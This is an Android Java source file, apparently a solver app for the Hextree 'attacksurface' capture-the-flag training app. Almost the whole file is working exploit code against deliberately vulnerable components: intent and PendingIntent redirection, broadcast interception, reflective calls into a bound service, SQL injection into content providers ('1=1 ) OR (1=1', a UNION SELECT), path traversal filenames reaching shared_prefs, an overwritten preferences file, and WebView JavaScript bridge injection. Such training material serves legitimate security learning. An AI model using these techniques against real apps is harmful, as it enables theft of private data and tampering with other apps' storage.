package com.example.HextreePOC;

import android.annotation.SuppressLint;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.ComponentName;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.ServiceConnection;
import android.content.pm.PackageManager;
import android.database.Cursor;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.Message;
import android.os.Messenger;
import android.os.RemoteException;
import android.util.Log;
import android.view.View;
import android.webkit.WebView;
import android.widget.Button;
import android.widget.Toast;

import androidx.activity.EdgeToEdge;
import androidx.activity.result.contract.ActivityResultContracts;
import androidx.annotation.Nullable;
import androidx.appcompat.app.AppCompatActivity;
import androidx.core.app.ActivityCompat;
import androidx.core.app.NotificationCompat;
import androidx.core.app.NotificationManagerCompat;
import androidx.core.content.FileProvider;

import java.io.BufferedReader;
import java.io.File;
import java.io.FileNotFoundException;
import java.io.FileOutputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;

import io.hextree.attacksurface.services.IFlag28Interface;
import io.hextree.attacksurface.services.IFlag29Interface;

public class MainActivity extends AppCompatActivity {

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        EdgeToEdge.enable(this);
        setContentView(R.layout.activity_main);
        Button flag1Sol = findViewById(R.id.flag1);
        flag1Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag1 = new Intent();
                flag1.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag1Activity"));
                startActivity(flag1);
            }
        });

        Button flag2Sol = findViewById(R.id.flag2);
        flag2Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag2 = new Intent();
                flag2.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag2Activity"));
                flag2.setAction("io.hextree.action.GIVE_FLAG");
                startActivity(flag2);
            }
        });

        Button flag3Sol = findViewById(R.id.flag3);
        flag3Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag3 = new Intent();
                flag3.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag3Activity"));
                flag3.setAction("io.hextree.action.GIVE_FLAG");
                flag3.setData(Uri.parse("https://app.hextree.io/map/android"));
                startActivity(flag3);
            }
        });


        Button flag4Sol = findViewById(R.id.flag4);
        flag4Sol.setOnClickListener(new View.OnClickListener() {
        int step = 0;
            @Override
            public void onClick(View v) {
                Intent flag4 = new Intent();
                flag4.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag4Activity"));
                if (step == 0) {
                    flag4.setAction("PREPARE_ACTION");
                    step++;
                } else if (step == 1) {
                    flag4.setAction("BUILD_ACTION");
                    step++;
                } else if (step == 2) {
                    flag4.setAction("GET_FLAG_ACTION");
                    step = 0;
                }
                startActivity(flag4);
            }
        });

        Button flag5Sol = findViewById(R.id.flag5);
        flag5Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag5 = new Intent();
                flag5.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag5Activity"));
                Intent intent2 = new Intent();
                intent2.putExtra("reason", "back");
                Intent intent1 = new Intent();
                intent1.putExtra("return", 42);
                intent1.putExtra("nextIntent", intent2);
                flag5.putExtra("android.intent.extra.INTENT", intent1);
                startActivity(flag5);
            }
        });

        Button flag6Sol = findViewById(R.id.flag6);
        flag6Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag6 = new Intent();
                flag6.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag5Activity"));
                Intent intent2 = new Intent();
                intent2.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag6Activity"));
                intent2.setFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
                intent2.putExtra("reason", "next");
                Intent intent1 = new Intent();
                intent1.putExtra("return", 42);
                intent1.putExtra("nextIntent", intent2);
                flag6.putExtra("android.intent.extra.INTENT", intent1);
                startActivity(flag6);
            }
        });

        Button flag7Sol = findViewById(R.id.flag7);
        flag7Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag7 = new Intent();
                flag7.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag7Activity"));
                flag7.setAction("OPEN");
                startActivity(flag7);
                v.postDelayed(() -> {
                    Intent flag7P2 = new Intent();
                    flag7P2.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag7Activity"));
                    flag7P2.setAction("REOPEN");
                    flag7P2.addFlags(Intent.FLAG_ACTIVITY_SINGLE_TOP);
                    startActivity(flag7P2);
                }, 100);
            }
        });

        Button flag8Sol = findViewById(R.id.flag8);
        flag8Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag8 = new Intent();
                flag8.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag8Activity"));
                Log.i("UTILS", Utils.dumpIntent(MainActivity.this, flag8));
                startActivityForResult(flag8, 0);
            }
        });

        Button flag9Sol = findViewById(R.id.flag9);
        flag9Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag9 = new Intent();
                flag9.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag9Activity"));
                startActivityForResult(flag9, 0);
            }
        });

        Button flag10Sol = findViewById(R.id.flag10);
        flag10Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Toast msg = Toast.makeText(MainActivity.this, "To solve this open the vulnerable app and press Flag 10 - ...", Toast.LENGTH_LONG);
                msg.show();
            }
        });

        Button flag11Sol = findViewById(R.id.flag11);
        flag11Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Toast msg = Toast.makeText(MainActivity.this, "To solve this open the vulnerable app and press Flag 11 - ...", Toast.LENGTH_LONG);
                msg.show();
            }
        });

        Button flag12Sol = findViewById(R.id.flag12);
        flag12Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag12Active = new Intent();
                flag12Active.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag12Activity"));
                flag12Active.putExtra("LOGIN", true);
                startActivity(flag12Active);
            }
        });

        Button flag13Sol = findViewById(R.id.flag13);
        flag13Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag13Active = new Intent(Intent.ACTION_VIEW, Uri.parse("hex://flag?action=give-me"));
                flag13Active.addCategory(Intent.CATEGORY_BROWSABLE);
                flag13Active.addCategory(Intent.CATEGORY_DEFAULT);
                flag13Active.putExtra("com.android.browser.application_id", "notnull");
                startActivity(flag13Active);
            }
        });

        Button flag14Sol = findViewById(R.id.flag14);
        flag14Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Toast msg = Toast.makeText(MainActivity.this, "To solve this open the vulnerable app and press Flag 14 - ...\nThen choose Flag14", Toast.LENGTH_LONG);
                msg.show();
            }
        });

        Button flag15Sol = findViewById(R.id.flag15);
        flag15Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag15Solver = new Intent();
                flag15Solver.setAction("io.hextree.action.GIVE_FLAG");
                flag15Solver.addCategory(Intent.CATEGORY_BROWSABLE);
                flag15Solver.addCategory(Intent.CATEGORY_DEFAULT);
                flag15Solver.putExtra("com.android.browser.application_id", "data");
                flag15Solver.putExtra("action", "flag");
                flag15Solver.putExtra("flag", true);
                startActivity(flag15Solver);
            }
        });

        Button flag16Sol = findViewById(R.id.flag16);
        flag16Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag16Solver = new Intent();
                flag16Solver.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.receivers.Flag16Receiver"));
                flag16Solver.putExtra("flag", "give-flag-16");
                sendBroadcast(flag16Solver);
            }
        });


        Button flag17Sol = findViewById(R.id.flag17);
        flag17Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag17Solver = new Intent();
                flag17Solver.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.receivers.Flag17Receiver"));
                flag17Solver.putExtra("flag", "give-flag-17");
                sendOrderedBroadcast(flag17Solver, null, new BroadcastReceiver() {
                    @Override
                    public void onReceive(Context context, Intent intent) {
                        String flag = String.valueOf(getResultExtras(true).getString("flag"));
                        Log.i("FLAG17", flag);
                        Toast flag17Toast = Toast.makeText(MainActivity.this, flag, Toast.LENGTH_LONG);
                        flag17Toast.show();
                    }
                },  null, 0, null, null);
            }
        });

        Button flag18Sol = findViewById(R.id.flag18);
        flag18Sol.setOnClickListener(new View.OnClickListener() {
            @SuppressLint("UnspecifiedRegisterReceiverFlag")
            @Override
            public void onClick(View v) {
                Context appContext = getApplicationContext();
                appContext.registerReceiver(new BroadcastReceiver() {
                    @Override
                    public void onReceive(Context context, Intent intent) {
                        String flag18 = intent.getStringExtra("flag");
                        Log.i("FLAG18", "REACHED");
                        Log.i("FLAG18", flag18);
                        Toast.makeText(MainActivity.this, flag18, Toast.LENGTH_LONG).show();
                        setResult(-1, "SOLVED", null);
                    }
                }, new IntentFilter("io.hextree.broadcast.FREE_FLAG"));
                Toast msg = Toast.makeText(MainActivity.this, "Broadcast receiver registered open the vulnerable app and click Flag 18 - ...", Toast.LENGTH_LONG);
                msg.show();
            }
        });

        Button flag19Sol = findViewById(R.id.flag19);
        flag19Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Toast.makeText(getApplicationContext(), "Open the vulnerable app in split screen with this app", Toast.LENGTH_LONG).show();
                Intent flag19Solver = new Intent();
                flag19Solver.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.receivers.Flag19Widget"));
                flag19Solver.setAction("action.APPWIDGET_UPDATE");
                Bundle extras = new Bundle();
                extras.putInt("appWidgetMaxHeight", 1094795585);
                extras.putInt("appWidgetMinHeight", 322376503);
                flag19Solver.putExtra("appWidgetOptions", extras);
                sendBroadcast(flag19Solver);
            }
        });

        Button flag20Sol = findViewById(R.id.flag20);
        flag20Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag20Solver = new Intent();
                flag20Solver.setAction("io.hextree.broadcast.GET_FLAG");
                flag20Solver.putExtra("give-flag", true);
                sendBroadcast(flag20Solver);
            }
        });

        Button flag21Sol = findViewById(R.id.flag21);
        flag21Sol.setOnClickListener(new View.OnClickListener() {
            @SuppressLint("UnspecifiedRegisterReceiverFlag")
            @Override
            public void onClick(View v) {
                Toast.makeText(MainActivity.this, "Open challenge app click on the flag 21, then in notifications click give flag", Toast.LENGTH_SHORT).show();
                Context appContext = getApplicationContext();
                appContext.registerReceiver(new BroadcastReceiver() {
                    @Override
                    public void onReceive(Context context, Intent intent) {
                        Log.i("FLAG21", "REACHED");
                        String flag = intent.getStringExtra("flag");
                        Log.i("FLAG21", flag);
                        Toast.makeText(MainActivity.this, flag, Toast.LENGTH_LONG).show();
                    }
                }, new IntentFilter("io.hextree.broadcast.GIVE_FLAG"));
            }
        });

        Button flag22Sol = findViewById(R.id.flag22);
        flag22Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent solver = new Intent();
                solver.setComponent(new ComponentName(getApplicationContext(), Flag22.class));
                PendingIntent pendingIntent = PendingIntent.getActivity(MainActivity.this, 0, solver, PendingIntent.FLAG_MUTABLE);
                Intent flag22Solver = new Intent();
                flag22Solver.setComponent(new ComponentName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag22Activity"));
                flag22Solver.putExtra("PENDING", pendingIntent);
                startActivity(flag22Solver);
            }
        });


        Button flag23Sol = findViewById(R.id.flag23);
        flag23Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Toast msg = Toast.makeText(MainActivity.this, "To solve this open the vulnerable app and press Flag 23 - ...", Toast.LENGTH_LONG);
                msg.show();
            }
        });

        Button flag24Sol = findViewById(R.id.flag24);
        flag24Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                Intent flag24Solver = new Intent();
                flag24Solver.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag24Service");
                flag24Solver.setAction("io.hextree.services.START_FLAG24_SERVICE");
                try {
                    ComponentName service = startService(flag24Solver);
                    if (service == null) {
                        Toast.makeText(MainActivity.this, "Start the vulnerable app then use this button", Toast.LENGTH_SHORT).show();
                    }

                } catch (Exception e) {
                    Toast.makeText(MainActivity.this, "Start the vulnerable app then use this button", Toast.LENGTH_SHORT).show();
                }
            }
        });

        Button flag25Sol = findViewById(R.id.flag25);
        Intent flag25Solver = new Intent();
        flag25Solver.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag25Service");
        flag25Solver.setAction("io.hextree.services.UNLOCK1");
        flag25Sol.setOnClickListener(new View.OnClickListener() {
            @Override
            public void onClick(View v) {
                try {
                    startService(flag25Solver);
                    if (flag25Solver.getAction().contains("UNLOCK1")) {
                        Toast.makeText(MainActivity.this, "Press me again", Toast.LENGTH_SHORT).show();
                        flag25Solver.setAction("io.hextree.services.UNLOCK2");
                    } else if (flag25Solver.getAction().contains("UNLOCK2")) {
                        flag25Solver.setAction("io.hextree.services.UNLOCK3");
                        Toast.makeText(MainActivity.this, "Check the vulnerable app", Toast.LENGTH_SHORT).show();
                    }
                } catch (Exception e) {
                    Toast.makeText(MainActivity.this, "Start the vulnerable app then use this button", Toast.LENGTH_SHORT).show();
                }
            }
        });

        {
            Button flag26Sol = findViewById(R.id.flag26);
            flag26Sol.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View v) {
                    Log.i("FLAG26", "button was clicked");
                    Intent flag26Solver = new Intent();
                    flag26Solver.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag26Service");
                    ServiceConnection flag26ServConn = new ServiceConnection() {
                        @Override
                        public void onServiceConnected(ComponentName name, IBinder service) {
                            Log.i("FLAG26", "Service is connected");
                            Messenger msgr = new Messenger(service);
                            Message msg = Message.obtain(null, 42);
                            try {
                                msgr.send(msg);
                                Log.i("FLAG26", "Message was send");
                            } catch (RemoteException e) {
                                Log.e("FLAG26", e.toString());
                                throw new RuntimeException(e);
                            }
                        }

                        @Override
                        public void onServiceDisconnected(ComponentName name) {

                        }
                    };

                    if (!bindService(flag26Solver, flag26ServConn, Context.BIND_AUTO_CREATE)) {
                        Log.e("FLAG26", "service isn't binded");
                    }
                }
            });
        }

        {
            Button flag27Sol = findViewById(R.id.flag27);
            flag27Sol.setOnClickListener(new View.OnClickListener() {
                @Override
                public void onClick(View v) {
                    Log.i("FLAG27", "Button click");
                    Intent flag27Solver = new Intent();
                    flag27Solver.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag27Service");
                    ServiceConnection flag27ServiceConn = new ServiceConnection() {
                        @Override
                        public void onServiceConnected(ComponentName name, IBinder service) {
                            Messenger msgr = new Messenger(service);
                            Message firstMsg = Message.obtain(null, 1);
                            Bundle msg1Bundle = new Bundle();
                            msg1Bundle.putString("echo", "give flag");
                            firstMsg.setData(msg1Bundle);
                            Message secondMsg = Message.obtain(null, 2);
                            secondMsg.obj = new Bundle();
                            secondMsg.replyTo = new Messenger(new Handler(Looper.getMainLooper(), msg -> {
                                String password = msg.getData().getString("password", "no password");
                                Log.i("FLAG27", msg.getData().toString());
                                Log.i("FLAG27", String.format("Password: %s", password));
                                ///  --- initializing third message --- ///
                                Message thirdMessage = Message.obtain(null, 3);
                                Bundle thirdBundle = new Bundle();
                                thirdBundle.putString("password", password);
                                thirdMessage.setData(thirdBundle);
                                thirdMessage.replyTo = new Messenger(new Handler(Looper.getMainLooper(), msg1 -> {
                                    Log.i("FLAG27", msg1.toString());
                                    return true;
                                }));
                                try {
                                    msgr.send(thirdMessage);
                                } catch (RemoteException e) {
                                    throw new RuntimeException(e);
                                }

                                return true;
                            }));
                            try {
                                msgr.send(firstMsg);
                                Log.i("FLAG27", "MSG 1 SENT");
                                msgr.send(secondMsg);
                                Log.i("FLAG27", "MSG 2 SENT");
                            } catch (RemoteException e) {
                                throw new RuntimeException(e);
                            }

                        }

                        @Override
                        public void onServiceDisconnected(ComponentName name) {

                        }
                    };

                    bindService(flag27Solver, flag27ServiceConn, Context.BIND_AUTO_CREATE);
                }
            });
            {
                Button flag28Sol = findViewById(R.id.flag28);
                flag28Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag28Service");
                        ServiceConnection mConnection = new ServiceConnection() {
                            @Override
                            public void onServiceConnected(ComponentName name, IBinder service) {
                                IFlag28Interface remoteService = IFlag28Interface.Stub.asInterface(service);
                                try {
                                    remoteService.openFlag();
                                } catch (RemoteException e) {
                                    throw new RuntimeException(e);
                                }
                            }

                            @Override
                            public void onServiceDisconnected(ComponentName name) {

                            }
                        };
                        bindService(intent, mConnection, BIND_AUTO_CREATE);
                    }
                });
            }

            {
                Button flag29Sol = findViewById(R.id.flag29);
                flag29Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.services.Flag29Service");
                        ServiceConnection mConnection = new ServiceConnection() {
                            @Override
                            public void onServiceConnected(ComponentName name, IBinder service) {
//                                IFlag29Interface remoteService = IFlag29Interface.Stub.asInterface(service);
//                                try {
//                                    String pw = remoteService.init();
//                                    remoteService.authenticate(pw);
//                                    remoteService.success();
//                                } catch (RemoteException e) {
//                                    throw new RuntimeException(e);
//                                }
                                try {
                                    ClassLoader classLoader = MainActivity.this.createPackageContext(
                                            "io.hextree.attacksurface",
                                            CONTEXT_IGNORE_SECURITY | CONTEXT_INCLUDE_CODE
                                    ).getClassLoader();
                                    Class<?> iRemoteClassService = classLoader.loadClass("io.hextree.attacksurface.services.IFlag29Interface");
                                    Class<?> Stub = null;
                                    for (Class<?> innerClass : iRemoteClassService.getDeclaredClasses()) {
                                        Log.i("Classes", innerClass.toString());
                                        if (innerClass.getSimpleName().equals("Stub")) {
                                            Stub = innerClass;
                                            break;
                                        }
                                    }

                                    Log.i("Classes", "REACHER2");
                                    Method asInterface = Stub.getDeclaredMethod("asInterface", IBinder.class);
                                    Object iRemoteObj = asInterface.invoke(null, service);
                                    Method remoteInit = iRemoteObj.getClass().getDeclaredMethod("init");
                                    String initResult = (String) remoteInit.invoke(iRemoteObj);
                                    Method remoteAuthenticate = iRemoteObj.getClass().getDeclaredMethod("authenticate", String.class);
                                    remoteAuthenticate.invoke(iRemoteObj, initResult);
                                    Method remoteSuccess = iRemoteObj.getClass().getDeclaredMethod("success");
                                    remoteSuccess.invoke(iRemoteObj);
                                } catch (PackageManager.NameNotFoundException e) {
                                    throw new RuntimeException(e);
                                } catch (ClassNotFoundException e) {
                                    throw new RuntimeException(e);
                                } catch (NoSuchMethodException e) {
                                    throw new RuntimeException(e);
                                } catch (InvocationTargetException e) {
                                    throw new RuntimeException(e);
                                } catch (IllegalAccessException e) {
                                    throw new RuntimeException(e);
                                }
                            }

                            @Override
                            public void onServiceDisconnected(ComponentName name) {

                            }
                        };
                        bindService(intent, mConnection, BIND_AUTO_CREATE);
                    }
                });
            }

            {
                Button flag30Sol = findViewById(R.id.flag30);
                flag30Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            Cursor cursor = getContentResolver().query(Uri.parse("content://io.hextree.flag30/success"), null, null, null);
                            if (cursor.moveToFirst()) {
                                do {
                                    StringBuilder sb = new StringBuilder();
                                    for (int i = 0; i < cursor.getColumnCount(); i++) {
                                        if (sb.length() > 0) {
                                            sb.append(", ");
                                        }
                                        sb.append(cursor.getColumnName(i) + " = " + cursor.getString(i));
                                    }
                                    Log.d("evil", sb.toString());
                                    Toast.makeText(MainActivity.this, sb.toString(), Toast.LENGTH_SHORT).show();
                                } while (cursor.moveToNext());
                            }
                        }
                    }
                });
            }

            {
                Button flag31Sol = findViewById(R.id.flag31);
                flag31Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            Cursor cursor = getContentResolver().query(Uri.parse("content://io.hextree.flag31/flag/31"), null, null, null);
                            if (cursor.moveToFirst()) {
                                do {
                                    StringBuilder sb = new StringBuilder();
                                    for (int i = 0; i < cursor.getColumnCount(); i++) {
                                        if (sb.length() > 0) {
                                            sb.append(", ");
                                        }
                                        sb.append(cursor.getColumnName(i) + " = " + cursor.getString(i));
                                    }
                                    Log.d("evil", sb.toString());
                                    Toast.makeText(MainActivity.this, sb.toString(), Toast.LENGTH_SHORT).show();
                                } while (cursor.moveToNext());
                            }
                        }
                    }
                });
            }

            {
                Button flag32Sol = findViewById(R.id.flag32);
                flag32Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                            Cursor cursor = getContentResolver().query(
                                    Uri.parse("content://io.hextree.flag32/flags"),
                                    null,
                                    "1=1 ) OR (1=1",
                                    null,
                                    null
                            );
                            if (cursor.moveToFirst()) {
                                do {
                                    StringBuilder sb = new StringBuilder();
                                    for (int i = 0; i < cursor.getColumnCount(); i++) {
                                        if (sb.length() > 0) {
                                            sb.append(", ");
                                        }
                                        sb.append(cursor.getColumnName(i) + " = " + cursor.getString(i));
                                    }
                                    Log.d("evil", sb.toString());
                                    if (!sb.toString().contains("flag32")) {
                                        continue;
                                    }
                                    Toast.makeText(MainActivity.this, sb.toString(), Toast.LENGTH_SHORT).show();
                                } while (cursor.moveToNext());
                            }
                        }
                    }
                });
            }
            {
                Button flag33Sol = findViewById(R.id.flag33);
                flag33Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag33Activity1");
                        intent.setAction("io.hextree.FLAG33");
                        startActivityForResult(intent, 331);
                    }
                });
            }

            {
                Button flag34Sol = findViewById(R.id.flag34);
                flag34Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag34Activity");
                        intent.putExtra("filename", "flags/flag34.txt");
                        startActivityForResult(intent, 34);
                    }
                });
            }


            {
                Button flag35Sol = findViewById(R.id.flag35);
                flag35Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag35Activity");
                        intent.putExtra("filename", "../flag35.txt");
                        startActivityForResult(intent, 35);
                    }
                });
            }

            {
                Button flag36Sol = findViewById(R.id.flag36);
                flag36Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag35Activity");
                        intent.putExtra("filename", "../shared_prefs/Flag36Preferences.xml");
                        startActivityForResult(intent, 36);
                    }
                });
            }

            {
                Button flag37Sol = findViewById(R.id.flag37);
                flag37Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.activities.Flag37Activity");
                        intent.setData(Uri.parse("content://io.hextree.provider/flag37"));
                        intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
                        startActivity(intent);
                    }
                });
            }

            {
                Button flag38Sol = findViewById(R.id.flag38);
                flag38Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {

                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.webviews.Flag38WebViewsActivity");
                        intent.putExtra("URL", "data:text/html,<button onclick=\"document.write(hextree.success(true))\">success(true)</button>");
                        intent.addFlags(Intent.FLAG_GRANT_READ_URI_PERMISSION);
                        startActivity(intent);
                    }
                });
            }
            {
                Button flag39Sol = findViewById(R.id.flag39);
                flag39Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        Intent intent = new Intent();
                        intent.setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.webviews.Flag39WebViewsActivity");
                        intent.putExtra("NAME", "<button onclick='window.hextree.success()'>Click me</button>");
                        startActivity(intent);
                    }
                });
            }
            {
                Button flag40Sol = findViewById(R.id.flag40);
                flag40Sol.setOnClickListener(new View.OnClickListener() {
                    @Override
                    public void onClick(View v) {
                        // FilesUtils.writeFile(getApplicationContext(), "poc.html", "<h1>HeyThere</h1>");
                        startActivity(new Intent().setClassName("io.hextree.attacksurface", "io.hextree.attacksurface.webviews.Flag40WebViewsActivity").putExtra("URL", "content://com.example.baseProject.provider/poc.html"));
                    }
                });
            }
        }
    }
    @Override
    protected void onActivityResult(int requestCode, int resultCode, @Nullable Intent data) {
        super.onActivityResult(requestCode, resultCode, data);
        Log.i("FLAG", Utils.dumpIntent(MainActivity.this, data));
        if (requestCode == 331) {
            Log.i("FLAG", "YOU ARE A GENIUS HAMD LL ALLAH");
            Intent intent = data;
            Uri uri = intent.getData();
            Cursor cursor = getContentResolver().query(uri, new String[]{"name", "value"}, "1=1 UNION SELECT title, content from Note", null, null);
            if (cursor.moveToFirst()) {
                do {
                    StringBuilder sb = new StringBuilder();
                    for (int i = 0; i < cursor.getColumnCount(); i++) {
                        if (sb.length() > 0) {
                            sb.append(", ");
                        }
                        sb.append(cursor.getColumnName(i) + " = " + cursor.getString(i));
                    }
                    Log.d("evil", sb.toString());
                    if (!sb.toString().contains("flag33")) {
                        continue;
                    }
                    Toast.makeText(MainActivity.this, sb.toString(), Toast.LENGTH_SHORT).show();
                } while (cursor.moveToNext());
            }
        } else if (requestCode == 34 || requestCode == 35) {
            Uri fileIntent34Uri = data.getData();
            InputStream inputFile = null;
            try {
                inputFile = getContentResolver().openInputStream(fileIntent34Uri);
                BufferedReader buffer = new BufferedReader(new InputStreamReader(inputFile));
                String line = buffer.readLine();
                Log.i("Flag34", line);
                startActivity(new Intent().setClass(this, flag34.class).putExtra("flag", line));
            } catch (FileNotFoundException e) {
                throw new RuntimeException(e);
            } catch (IOException e) {
                throw new RuntimeException(e);
            }
        } else if (requestCode == 36) {
            Uri fileIntentUri = data.getData();
            try {
                OutputStream outFile = getContentResolver().openOutputStream(fileIntentUri);
                StringBuilder payload = new StringBuilder();
                payload.append("<?xml version='1.0' encoding='utf-8' standalone='yes' ?>\n");
                payload.append("<map>\n");
                payload.append("    <boolean name=\"solved\" value=\"true\" />\n");
                payload.append("</map>\n");

                outFile.write(payload.toString().getBytes());
                outFile.close();
                Toast.makeText(this, "Reopen the challnege from the vulnerable app", Toast.LENGTH_SHORT).show();
            } catch (Exception e) {
                throw new RuntimeException(e);
            }
        }
    }
}

